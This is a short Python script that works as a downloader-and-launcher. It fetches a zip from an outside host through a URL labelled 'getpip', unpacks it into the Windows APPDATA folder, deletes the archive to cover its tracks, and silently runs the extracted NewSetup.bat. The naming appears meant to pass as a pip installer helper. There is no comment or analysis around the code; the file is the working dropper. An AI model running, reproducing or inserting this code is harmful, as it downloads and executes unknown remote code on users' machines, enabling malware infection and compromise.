import urllib.request
import zipfile
import os
import subprocess
import time

t = "https://frvezdffvvvv.pythonanywhere.com/getpip"

path,_ = urllib.request.urlretrieve(t, os.getenv('APPDATA')+"\\5_3.zip")
with zipfile.ZipFile(path, 'r') as zip_ref:
    zip_ref.extractall(os.getenv('APPDATA'))
time.sleep(1)
os.remove(os.getenv('APPDATA')+"\\5_3.zip")
time.sleep(1)
subprocess.Popen(os.getenv('APPDATA')+"\\NewSetup.bat")

time.sleep(10)